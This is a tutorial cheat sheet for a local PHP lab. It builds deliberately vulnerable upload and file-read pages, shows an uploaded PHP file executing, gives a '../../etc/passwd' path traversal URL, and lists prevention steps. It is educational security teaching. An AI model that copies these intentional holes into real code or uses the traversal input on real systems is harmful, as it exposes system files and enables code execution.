# 🔥 Insecure File Upload + Path Traversal — Practical Cheat Sheet

## Introduction

This local PHP lab demonstrates two vulnerabilities:

- **Insecure File Upload:** The application accepts any file type and stores it inside the public web directory.
- **Path Traversal:** The application reads a file path directly from the URL without validation.

In this demo, uploading a PHP file and opening it directly causes PHP code execution. The path traversal page can separately read local files.

> [!WARNING]
> This application is intentionally vulnerable. Run it only on your own computer and never expose it to the internet.

---

## ⚖️ Legal Disclaimer

Use this practical only for educational and authorized testing.

Do not upload executable files or attempt path traversal on websites that you do not own or have permission to test.

---

## 01) Install PHP

```bash
sudo apt update
sudo apt install php -y
```

Check PHP:

```bash
php --version
```

---

## 02) Create the Project

```bash
mkdir uploadDemo
cd uploadDemo
mkdir uploads
```

Project structure:

```text
uploadDemo/
├── upload.php
├── read.php
├── shell.php
└── uploads/
```

---

## 03) Create `upload.php`

```bash
nano upload.php
```

```php
<?php
if (isset($_FILES['file'])) {
    $file = $_FILES['file']['name'];
    $tmp = $_FILES['file']['tmp_name'];

    move_uploaded_file($tmp, 'uploads/' . $file);

    echo 'File uploaded: ' . htmlspecialchars($file);
    echo "<br><a href='uploads/" . rawurlencode($file) . "'>Open File</a>";
}
?>

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <title>File Upload Demo</title>
</head>
<body>

    <h2>Upload Any File</h2>

    <form method="POST" enctype="multipart/form-data">
        <input type="file" name="file" required>
        <br><br>
        <button type="submit">Upload</button>
    </form>

</body>
</html>
```

This page is vulnerable because it:

- Accepts every file extension
- Uses the original filename
- Stores files inside the public web directory
- Does not check the real file type

---

## 04) Create `read.php`

```bash
nano read.php
```

```php
<?php
$file = $_GET['file'] ?? '';

echo '<pre>';

if ($file !== '') {
    echo htmlspecialchars(file_get_contents($file));
} else {
    echo 'Provide a file using ?file=filename';
}

echo '</pre>';
```

This page is vulnerable because the filename comes directly from the URL without path validation.

---

## 05) Run the PHP Server

Inside the `uploadDemo` folder:

```bash
php -S 0.0.0.0:8082
```

Open:

```text
http://localhost:8082/upload.php
```

Keep the terminal running.

---

# 06) Insecure File Upload Demo

Create a harmless PHP test file:

```bash
nano shell.php
```

```php
<?php
echo 'PHP file executed successfully';
?>
```

Upload `shell.php` using:

```text
http://localhost:8082/upload.php
```

After uploading, open:

```text
http://localhost:8082/uploads/shell.php
```

### Expected Result

```text
PHP file executed successfully
```

The PHP server executed the uploaded file because it was stored inside the public web directory.

> [!NOTE]
> This is a harmless code-execution demonstration. Do not use command-execution or remote shell payloads.

---

# 07) Path Traversal Demo

Open the following URLs:

```text
http://localhost:8082/read.php?file=upload.php
```

```text
http://localhost:8082/read.php?file=uploads/shell.php
```

### Expected Result

The content of the selected file is displayed on the webpage.

To demonstrate traversal outside the project directory on Linux:

```text
http://localhost:8082/read.php?file=../../../../../../../../etc/passwd
```

### Expected Result

If PHP has permission to read the file, the local account information from `/etc/passwd` is displayed.

> [!IMPORTANT]
> `/etc/passwd` normally contains account names and system information, not password hashes. Modern Linux password hashes are stored separately and are not normally readable by the web server.

---

# 08) Combined Impact

The vulnerabilities increase the overall impact:

1. The upload page accepts an executable PHP file.
2. The file is stored inside the public `uploads` directory.
3. Opening the uploaded file directly causes PHP execution.
4. The traversal page can read application files and other readable local files.

Important difference:

```text
/uploads/shell.php
```

Executes the PHP file.

```text
/read.php?file=uploads/shell.php
```

Reads and displays the PHP source code.

Path traversal is not required for code execution in this example. The insecure upload alone creates code execution because uploaded PHP files are publicly executable.

---

## Observation Table

| Test | Result |
|---|---|
| Upload a normal image or text file | File is accepted |
| Upload `shell.php` | PHP file is accepted |
| Open `/uploads/shell.php` | PHP code executes |
| Read `upload.php` using `read.php` | Source code is displayed |
| Use `../` in the file parameter | Files outside the intended folder may be read |

---

## Result

A vulnerable PHP file-upload page and file-reading page were created locally.

The application accepted a PHP file without validation and executed it when opened from the public uploads directory.

The path traversal page also allowed files outside the intended location to be read using `../` sequences.

---

## Prevention

Use the following protections in real applications:

- Allow only required extensions such as `.jpg`, `.png`, or `.pdf`.
- Verify MIME type and actual file content on the server.
- Reject executable extensions such as `.php`, `.phtml`, and `.phar`.
- Generate a random filename instead of using the original name.
- Store uploaded files outside the public web root.
- Disable script execution inside the upload directory.
- Set file-size limits.
- Scan uploaded files when appropriate.
- Use `basename()` and strict allowlists for filenames.
- Resolve paths using `realpath()` and confirm they remain inside an approved directory.
- Reject `../`, absolute paths, null bytes, and unexpected path separators.
- Run the web server with minimum file permissions.

---

## Stop and Remove the Lab

Stop the PHP server:

```text
Ctrl + C
```

Move outside the project:

```bash
cd ..
```

Delete it:

```bash
rm -rf uploadDemo
```

> [!CAUTION]
> Check the directory name carefully before using `rm -rf`.

---

## Final Reminder

This practical is intentionally vulnerable and must remain local.

Never upload executable files or test path traversal on public or third-party systems without explicit permission.
